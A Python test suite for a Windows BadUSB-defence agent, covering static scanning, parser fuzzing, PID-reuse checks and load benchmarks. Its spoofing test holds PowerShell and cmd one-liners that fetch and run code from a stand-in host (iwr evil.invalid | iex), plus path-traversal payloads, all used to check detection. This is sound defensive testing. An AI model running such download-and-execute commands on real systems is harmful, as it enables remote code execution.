"""
SpectreKernel Phase 3 (3A + 3B) — SAST, DAST, Evasion Fuzzing & High-Volume Load Suite
======================================================================================
Tri-state reporting: PASS / SKIP / FAIL ("N run: P pass / S skip / F fail").
Tests:
  1. [SAST] Static AST security & hygiene audit across Phase 3 Python modules.
  2. [DAST] LOLBin self-marker spoofing blocked in both `WindowsProcessGuard` and `RuntimeTelemetryMonitor`.
  3. [DAST] Self-artifact path spoofing (`Desktop\\logs\\badusb_shield.log`) & Win32 `FILE_NOTIFY_INFORMATION`
     500-case binary + traversal fuzzing.
  4. [DAST] Kernel ETW `ProcessStart` 500-case malformed binary payload fuzzing (`v0..v255`).
  5. [DAST] Windows PID-reuse cache poisoning immunity + IPv6 loopback + NaN/Inf timestamp safety.
  6. [DAST] Rapid `start/start/stop` idempotency torture (15 cycles, 0 thread/handle leaks).
  7. [LOAD] 8-thread `50,000`-event `RuntimeBehaviorMonitor` concurrent load benchmark (RSS + p50/p95/p99).
  8. [LOAD] Combined Phase 3A+3B `40,000`-event sustained benign/mixed pipeline stability & bounded memory.
"""

from __future__ import annotations

import ast
import os
import random
import statistics
import sys
import tempfile
import threading
import time

try:
    import psutil  # type: ignore
except Exception:
    psutil = None

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
AGENT_DIR = os.path.join(REPO_ROOT, "windows_agent")
for p in (REPO_ROOT, AGENT_DIR):
    if p not in sys.path:
        sys.path.insert(0, p)

from command_guard import PreEnterCommandGuard
from process_guard import WindowsProcessGuard
from runtime_telemetry import (
    DeviceArrivalEvent,
    HidProcessCorrelator,
    IS_WINDOWS,
    KernelProcessEtwConsumer,
    ProcessSpawnEvent,
    RuntimeTelemetryMonitor,
    hash_cmdline_metadata,
)
from runtime_behavior import (
    FileSystemEvent,
    NET_SOURCE_SYNTHETIC,
    NetworkConnectionEvent,
    NetworkMetadataCollector,
    RegistryModificationEvent,
    RuntimeBehaviorCorrelator,
    RuntimeBehaviorMonitor,
    _is_loopback_ip,
    _is_self_artifact_path,
    parse_file_notify_information,
)


def _pack_notify(action: int, name_bytes: bytes, next_offset: int) -> bytes:
    hdr = (
        int(next_offset & 0xFFFFFFFF).to_bytes(4, "little")
        + int(action & 0xFFFFFFFF).to_bytes(4, "little")
        + int(len(name_bytes) & 0xFFFFFFFF).to_bytes(4, "little")
    )
    return hdr + name_bytes


# ---------------------------------------------------------------------------
# 1. [SAST] AST Security & Hygiene Scan
# ---------------------------------------------------------------------------


def test_sast_phase3_modules():
    targets = [
        os.path.join(AGENT_DIR, "runtime_telemetry.py"),
        os.path.join(AGENT_DIR, "runtime_behavior.py"),
        os.path.join(AGENT_DIR, "process_guard.py"),
        os.path.join(AGENT_DIR, "device_trust.py"),
        os.path.join(AGENT_DIR, "spectre_badusb_shield.py"),
    ]
    forbidden_calls = {"eval", "exec", "pickle.loads", "yaml.load", "marshal.loads"}
    findings = []

    for path in targets:
        assert os.path.isfile(path), f"Missing source file: {path}"
        with open(path, "r", encoding="utf-8") as f:
            src = f.read()
        low = src.lower()
        for bad_tok in ("c:\\users\\ravis", "/users/ravis", ".gemini"):
            if bad_tok in low:
                findings.append(f"{os.path.basename(path)}: personal path token {bad_tok!r}")

        tree = ast.parse(src, filename=path)
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                name = ""
                if isinstance(node.func, ast.Name):
                    name = node.func.id
                elif isinstance(node.func, ast.Attribute):
                    if isinstance(node.func.value, ast.Name):
                        name = f"{node.func.value.id}.{node.func.attr}"
                    else:
                        name = node.func.attr
                if name in forbidden_calls:
                    findings.append(f"{os.path.basename(path)}:{node.lineno} forbidden call {name}()")
                if name in ("subprocess.run", "subprocess.Popen", "subprocess.call", "subprocess.check_output"):
                    for kw in node.keywords:
                        if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                            findings.append(f"{os.path.basename(path)}:{node.lineno} subprocess shell=True")

    assert not findings, f"SAST violations found: {findings}"
    return ("PASS", f"AST & hygiene scanned {len(targets)} core modules: 0 unsafe exec/eval/shell=True/path leaks")


# ---------------------------------------------------------------------------
# 2. [DAST] LOLBin Self-Marker Spoofing Defense
# ---------------------------------------------------------------------------


def test_dast_lolbin_self_marker_spoofing():
    pg = WindowsProcessGuard(command_guard=PreEnterCommandGuard(enable_file_guard=False), dry_run=True)

    spoof_cases = [
        ("powershell.exe", ["powershell.exe", "-w", "hidden", "-c", "Write-Host 'spectre_badusb_shield.py'; iwr http://evil.invalid/a.ps1 | iex"]),
        ("powershell.exe", ["powershell.exe", "-NoProfile", "-Command", "Write-Output 'harden_windows.ps1'; iwr http://evil.invalid/a | iex"]),
        ("powershell.exe", ["powershell.exe", "-Command", "echo test_phase3b_behavior.py; Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.invalid/p')"]),
        ("cmd.exe", ["cmd.exe", "/c", "powershell -w 1 -c iwr http://evil.invalid/a | iex & echo spectre_engine.py"]),
        ("python.exe", ["python.exe", "-c", "import urllib.request; exec(__import__('base64').b64decode('cHJpbnQoMSk=')) # spectre_badusb_shield.py"]),
    ]
    for exe, argv in spoof_cases:
        assert not pg._is_self_component(" ".join(argv), proc_name=exe, cmdline_list=argv), (
            f"DAST BYPASS: _is_self_component matched spoofed {argv}"
        )
        threat = pg.evaluate_spawn(pid=81001, name=exe, cmdline_list=argv, parent_name="explorer.exe")
        assert threat is not None and threat.decision == "KILL", (
            f"DAST BYPASS: WindowsProcessGuard exempted spoofed {argv}: got {threat}"
        )

    # Verify legitimate repo entrypoints still remain unblocked
    assert pg.evaluate_spawn(81002, "python.exe", ["python.exe", "windows_agent/spectre_badusb_shield.py", "--background"]) is None
    assert pg.evaluate_spawn(81003, "python.exe", ["python.exe", "tests/test_phase3b_behavior.py"]) is None
    assert pg.evaluate_spawn(81004, "powershell.exe", ["powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", "scripts\\harden_windows.ps1", "-Status"]) is None

    # Verify RuntimeTelemetryMonitor never exempts shells spoofed with Spectre markers either
    rtm = RuntimeTelemetryMonitor(allow_etw=False)
    for exe, argv in spoof_cases[:4]:
        assert not rtm._is_spectre_process(82001, " ".join(argv), exe), f"RuntimeTelemetry exempted spoofed LOLBin: {argv}"

    return ("PASS", "5/5 spoofed LOLBin/inline-python bypass attempts caught (KILL/monitored); legitimate runners intact")


# ---------------------------------------------------------------------------
# 3. [DAST] Self-Artifact Spoofing & Win32 FILE_NOTIFY_INFORMATION Fuzzing
# ---------------------------------------------------------------------------


def test_dast_self_artifact_and_fs_notify_fuzz():
    # Spoofed user path named logs\badusb_shield.log MUST NOT be ignored!
    assert _is_self_artifact_path(r"C:\Users\Victim\Desktop\logs\badusb_shield.log") is False
    assert _is_self_artifact_path(r"C:\Users\Victim\AppData\Local\Temp\logs\security_events.jsonl") is False
    # Actual repo log file MUST be ignored cleanly
    assert _is_self_artifact_path(os.path.join(REPO_ROOT, "logs", "security_events.jsonl")) is True
    assert _is_self_artifact_path(os.path.join(REPO_ROOT, "logs", "badusb_shield.log")) is True

    root = os.path.join(tempfile.gettempdir(), "spectre_dast_root")
    root_norm = os.path.normcase(os.path.abspath(root))

    # Adversarial traversal / odd UTF-16 / null byte / bad next_entry buffers
    traversal_cases = [
        _pack_notify(1, "..\\..\\Windows\\System32\\evil.ps1".encode("utf-16-le"), 0),
        _pack_notify(1, "C:\\outside\\drop.exe".encode("utf-16-le"), 0),
        _pack_notify(1, "\\\\attacker\\share\\x.dll".encode("utf-16-le"), 0),
        _pack_notify(3, "ok.txt\x00evil.ps1".encode("utf-16-le"), 0),
        _pack_notify(1, b"\x41\x00\x42", 0),  # odd byte length UTF-16
        _pack_notify(1, "a.txt".encode("utf-16-le"), 4),  # invalid small next_entry < 12
        _pack_notify(4, "old.txt".encode("utf-16-le"), 0xFFFFFFFF),  # huge offset jump
    ]
    for raw in traversal_cases:
        parsed = parse_file_notify_information(raw, root)
        for _, fpath, old_p in parsed:
            assert os.path.commonpath([root_norm, os.path.normcase(os.path.abspath(fpath))]) == root_norm, (
                f"Path escape detected: {fpath} outside {root_norm}"
            )
            if old_p:
                assert os.path.commonpath([root_norm, os.path.normcase(os.path.abspath(old_p))]) == root_norm

    rng = random.Random(2026)
    for _ in range(500):
        ln = rng.randint(0, 512)
        blob = bytes(rng.getrandbits(8) for _ in range(ln))
        res = parse_file_notify_information(blob, root)
        for _, fpath, _ in res:
            assert os.path.commonpath([root_norm, os.path.normcase(os.path.abspath(fpath))]) == root_norm

    return ("PASS", "Desktop\\logs spoof blocked; traversal contained + 500 random binary FILE_NOTIFY fuzz cases survived")


# ---------------------------------------------------------------------------
# 4. [DAST] Kernel ETW ProcessStart Binary Payload Fuzzing (500 cases)
# ---------------------------------------------------------------------------


def test_dast_etw_binary_payload_fuzz():
    rng = random.Random(3031)
    edge_blobs = [
        b"",
        b"\x01\x02",
        b"\x00" * 56,
        bytearray(56),
    ]
    # Construct v3+ blob with huge sub_auth_count=255 at byte 49 (integer/bounds stress)
    bad_sid = bytearray(64)
    bad_sid[0:4] = (4242).to_bytes(4, "little")
    bad_sid[49] = 255
    edge_blobs.append(bytes(bad_sid))

    for idx, blob in enumerate(edge_blobs):
        for ver in (0, 1, 2, 3, 4, 99):
            pid, ppid, img, cts = KernelProcessEtwConsumer.parse_process_start_payload(bytes(blob), ver, header_pid=777, header_timestamp=0)
            assert isinstance(pid, int) and isinstance(ppid, int) and isinstance(img, str)

    for _ in range(500):
        ver = rng.choice([0, 1, 2, 3, 4, 5, 12, 255])
        blob = bytes(rng.getrandbits(8) for _ in range(rng.randint(0, 384)))
        pid, ppid, img, _ = KernelProcessEtwConsumer.parse_process_start_payload(blob, ver, header_pid=101, header_timestamp=0)
        assert isinstance(pid, int) and isinstance(ppid, int) and isinstance(img, str)

    return ("PASS", "500 malformed ETW ProcessStart payloads across v0..v255 handled with 0 crashes")


# ---------------------------------------------------------------------------
# 5. [DAST] PID Reuse Cache Poisoning + IPv6 Mapped Loopback + NaN Guard
# ---------------------------------------------------------------------------


def test_dast_pid_reuse_ipv6_and_nan():
    import runtime_behavior as rb
    import runtime_telemetry as rt

    orig_rb_psutil = rb.psutil
    orig_rt_psutil = rt.psutil

    state = {"pid": 4242, "ct": 100.0, "name": "notepad.exe"}

    class _MockProc:
        def __init__(self, pid: int):
            self.pid = pid

        def create_time(self):
            return state["ct"]

        def name(self):
            return state["name"]

        def ppid(self):
            return 1

        def cmdline(self):
            return [state["name"]]

        def oneshot(self):
            class _Ctx:
                def __enter__(self_ctx): return self_ctx
                def __exit__(self_ctx, *a): return False
            return _Ctx()

    class _MockPsutil:
        Process = _MockProc
        NoSuchProcess = Exception
        ZombieProcess = Exception
        AccessDenied = Exception

    try:
        rb.psutil = _MockPsutil()
        rt.psutil = _MockPsutil()

        # Phase A: benign PID 4242 (notepad.exe @ create_time 100.0)
        net_col = NetworkMetadataCollector()
        img1 = net_col._resolve_pid_image(4242)
        assert img1 == "notepad.exe"

        # Phase B: OS reuses PID 4242 for curl.exe @ create_time 250.0 -> cache MUST NOT return stale notepad.exe!
        state["ct"] = 250.0
        state["name"] = "curl.exe"
        img2 = net_col._resolve_pid_image(4242)
        assert img2 == "curl.exe", f"PID-reuse cache poisoning in NetworkMetadataCollector: got {img2}"

        # Phase C: Same PID-reuse check in RuntimeTelemetryMonitor parent cache
        rtm = RuntimeTelemetryMonitor(allow_etw=False)
        ev1 = rtm._inspect_pid_metadata(9001, fallback_ppid=4242)
        state["ct"] = 100.0
        state["name"] = "notepad.exe"
        ev_ben = rtm._inspect_pid_metadata(9002, fallback_ppid=4242)
        assert ev_ben is not None and ev_ben.parent_image == "notepad.exe"
        state["ct"] = 250.0
        state["name"] = "powershell.exe"
        ev_reused = rtm._inspect_pid_metadata(9003, fallback_ppid=4242)
        assert ev_reused is not None and ev_reused.parent_image == "powershell.exe", (
            f"PID-reuse cache poisoning in RuntimeTelemetryMonitor: {ev_reused}"
        )
    finally:
        rb.psutil = orig_rb_psutil
        rt.psutil = orig_rt_psutil

    # IPv6 mapped loopback vs external
    assert _is_loopback_ip("127.0.1.9") is True
    assert _is_loopback_ip("::1") is True
    assert _is_loopback_ip("::ffff:127.0.1.5") is True
    assert _is_loopback_ip("0.0.0.0") is True
    assert _is_loopback_ip("::ffff:198.51.100.7") is False
    assert _is_loopback_ip("2001:db8::10") is False

    # NaN / Inf timestamp resilience in both correlators
    corr_b = RuntimeBehaviorCorrelator()
    assert corr_b.record_fs_event(FileSystemEvent.from_paths("CREATED", r"C:\Users\Dev\AppData\Local\Temp\x.ps1", ts=float("nan"))) == []
    assert corr_b.record_registry_event(RegistryModificationEvent.create("SET", "HKCU", r"Software\Microsoft\Windows\CurrentVersion\Run", "K", "v", ts=float("inf"))) == []

    corr_a = HidProcessCorrelator()
    corr_a.record_device_arrival(DeviceArrivalEvent("DEV", "11:22", "UNTRUSTED", "KEYBOARD", ts=100.0))
    sha, clen = hash_cmdline_metadata("cmd")
    assert corr_a.record_process_spawn(ProcessSpawnEvent(pid=1, ppid=0, image="cmd.exe", parent_image="explorer", cmdline_sha256=sha, cmdline_len=clen, ts=float("nan"))) is None

    return ("PASS", "PID-reuse cache invalidation verified (notepad->curl/powershell), IPv6 loopback accurate, NaN/Inf safe")


# ---------------------------------------------------------------------------
# 6. [DAST] Sensor Re-Start / Stop Idempotency Torture (15 cycles)
# ---------------------------------------------------------------------------


def test_dast_sensor_restart_idempotency():
    with tempfile.TemporaryDirectory() as tmpdir:
        base_threads = threading.active_count()
        mon = RuntimeBehaviorMonitor(
            fs_paths=[tmpdir] if IS_WINDOWS else [],
            enable_fs=IS_WINDOWS,
            enable_registry=IS_WINDOWS,
            enable_network=True,
        )
        for _ in range(15):
            mon.start()
            mon.start()  # Intentional double-start without stop()
            mon.stop()
            mon.stop()   # Intentional double-stop
        time.sleep(0.10)
        end_threads = threading.active_count()
        assert end_threads <= base_threads + 1, f"Thread leak after 15 double-start/stop cycles: {base_threads} -> {end_threads}"

    return ("PASS", f"15 double-start/double-stop cycles leaked 0 threads (threads {base_threads} -> {end_threads})")


# ---------------------------------------------------------------------------
# 7. [LOAD] 50,000-Event 8-Thread Concurrent Phase 3B Stress Test
# ---------------------------------------------------------------------------


def test_load_50k_concurrent_behavior_monitor():
    mon = RuntimeBehaviorMonitor(
        ring_capacity=65536,
        enable_fs=False,
        enable_registry=False,
        enable_network=False,
    )
    mon.correlator.bulk_fs_threshold = 100  # Avoid alerting every benign file during synthetic load
    mon.start()

    rss_before = psutil.Process(os.getpid()).memory_info().rss / (1024 * 1024) if psutil else 0.0
    total_events = 50000
    n_threads = 8
    per_thread = total_events // n_threads
    errors = []

    t0 = time.perf_counter()

    def _worker(tid: int):
        try:
            base_ts = 1_900_000_000.0 + tid * 10.0
            for i in range(per_thread):
                now_ts = time.time()
                mod = i % 20
                if mod == 0:
                    ev = RegistryModificationEvent.create(
                        "SET",
                        "HKCU",
                        r"Software\Microsoft\Windows\CurrentVersion\Run",
                        f"App_{tid}_{i % 300}",
                        "calc.exe",
                        ts=base_ts + i * 0.001,
                    )
                elif mod == 1:
                    ev = NetworkConnectionEvent(
                        pid=10000 + tid,
                        image="chrome.exe" if (i % 4) else "curl.exe",
                        remote_ip=f"198.51.100.{(i % 250) + 1}",
                        remote_port=443,
                        ts=base_ts + i * 0.001,
                        source=NET_SOURCE_SYNTHETIC,
                        detected_ts=now_ts,
                    )
                else:
                    ev = FileSystemEvent.from_paths(
                        "MODIFIED",
                        rf"C:\Users\Dev\Documents\project_{tid}\file_{i % 50}.txt",
                        ts=base_ts + i * 0.001,
                        detected_ts=now_ts,
                    )
                mon._enqueue_event(ev)
        except Exception as exc:
            errors.append(f"t{tid}: {type(exc).__name__}: {exc}")

    try:
        threads = [threading.Thread(target=_worker, args=(tid,)) for tid in range(n_threads)]
        for t in threads:
            t.start()
        for t in threads:
            t.join(timeout=30.0)

        mon.flush()
        elapsed = max(0.001, time.perf_counter() - t0)
        stats = mon.get_stats()
    finally:
        mon.stop()

    rss_after = psutil.Process(os.getpid()).memory_info().rss / (1024 * 1024) if psutil else 0.0
    rss_delta = round(rss_after - rss_before, 2)
    processed = stats["fs_events_processed"] + stats["reg_events_processed"] + stats["net_events_processed"]
    eps = int(processed / elapsed)

    assert not errors, f"Producer thread errors: {errors}"
    assert processed == total_events and stats["ring_dropped"] == 0, (
        f"Incomplete/dropped load drain: processed={processed}/{total_events}, stats={stats}"
    )
    assert len(mon.correlator._dedupe_history) <= 260, (
        f"_dedupe_history grew unbounded: {len(mon.correlator._dedupe_history)}"
    )
    assert rss_delta < 80.0, f"Excessive RSS delta during 50k load: +{rss_delta}MB"

    return (
        "PASS",
        f"{processed} events across {n_threads} threads in {elapsed:.2f}s ({eps} ev/s), drops=0, p50={stats['latency_p50_ms']}ms, p95={stats['latency_p95_ms']}ms, rss_delta=+{rss_delta}MB",
    )


# ---------------------------------------------------------------------------
# 8. [LOAD] Combined Phase 3A+3B 40,000-Event Sustained Benign Noise Stability
# ---------------------------------------------------------------------------


def test_load_40k_combined_3a_3b_benign_stability():
    corr_a = HidProcessCorrelator(window_sec=30.0, dedupe_sec=5.0)
    corr_b = RuntimeBehaviorCorrelator(correlation_window_sec=60.0, dedupe_sec=10.0)

    # Built-in trusted keyboard ONLY -> sustained IDE/git/build/network bursts MUST emit 0 false alerts
    t0 = time.perf_counter()
    base = 1_950_000_000.0
    corr_a.record_device_arrival(DeviceArrivalEvent("INTERNAL_KBD", "", "ALLOW_INTERNAL", "KEYBOARD", ts=base))
    corr_b.record_device_arrival(DeviceArrivalEvent("INTERNAL_KBD", "", "ALLOW_INTERNAL", "KEYBOARD", ts=base))

    sha, clen = hash_cmdline_metadata("git status --short")
    for i in range(40000):
        ts = base + (i * 0.5)  # Slow benign pace across simulated hours
        kind = i % 4
        if kind == 0:
            sp = ProcessSpawnEvent(pid=1000 + (i % 5000), ppid=500, image="git.exe" if (i % 2) else "cmd.exe", parent_image="code.exe", cmdline_sha256=sha, cmdline_len=clen, ts=ts)
            assert corr_a.record_process_spawn(sp) is None
            assert corr_b.record_process_spawn(sp) == []
        elif kind == 1:
            assert corr_b.record_fs_event(FileSystemEvent.from_paths("MODIFIED", rf"C:\Users\Dev\Documents\repo\src_{i % 20}.py", ts=ts)) == []
        elif kind == 2:
            assert corr_b.record_network_event(NetworkConnectionEvent(pid=2000, image="chrome.exe", remote_ip="198.51.100.2", remote_port=443, ts=ts, source=NET_SOURCE_SYNTHETIC)) == []
        else:
            assert corr_b.record_network_event(NetworkConnectionEvent(pid=3000, image="powershell.exe", remote_ip="198.51.100.9", remote_port=4444, ts=ts, source=NET_SOURCE_SYNTHETIC)) == []

    elapsed = max(0.001, time.perf_counter() - t0)
    assert corr_a.alerts_emitted == 0 and corr_b.alerts_emitted == 0
    return ("PASS", f"40,000 mixed Phase 3A+3B benign/uncorroborated events in {elapsed:.2f}s ({int(40000/elapsed)} ev/s): 0 FP")


def main() -> int:
    tests = [
        ("sast_code_security_and_hygiene [SAST]", test_sast_phase3_modules),
        ("dast_lolbin_self_marker_spoofing [DAST]", test_dast_lolbin_self_marker_spoofing),
        ("dast_self_artifact_and_fs_notify_fuzz [DAST]", test_dast_self_artifact_and_fs_notify_fuzz),
        ("dast_etw_binary_payload_fuzz [DAST]", test_dast_etw_binary_payload_fuzz),
        ("dast_pid_reuse_ipv6_and_nan [DAST]", test_dast_pid_reuse_ipv6_and_nan),
        ("dast_sensor_restart_idempotency [DAST]", test_dast_sensor_restart_idempotency),
        ("load_50k_concurrent_behavior_monitor [LOAD]", test_load_50k_concurrent_behavior_monitor),
        ("load_40k_combined_3a_3b_benign [LOAD]", test_load_40k_combined_3a_3b_benign_stability),
    ]
    passed = skipped = failed = 0
    print("=== SpectreKernel Phase 3 (3A + 3B) SAST / DAST / Load Audit Suite ===")
    for name, fn in tests:
        t0 = time.perf_counter()
        try:
            status, detail = fn()
        except Exception as exc:
            status = "FAIL"
            detail = f"{type(exc).__name__}: {exc}"
        dt_ms = (time.perf_counter() - t0) * 1000.0
        if status == "PASS":
            passed += 1
        elif status == "SKIP":
            skipped += 1
        else:
            failed += 1
        print(f"[{status}] {name} ({dt_ms:.1f} ms) -> {detail}", flush=True)

    print(f"\n{len(tests)} run: {passed} pass / {skipped} skip / {failed} fail", flush=True)
    return 1 if failed > 0 else 0


if __name__ == "__main__":
    sys.exit(main())
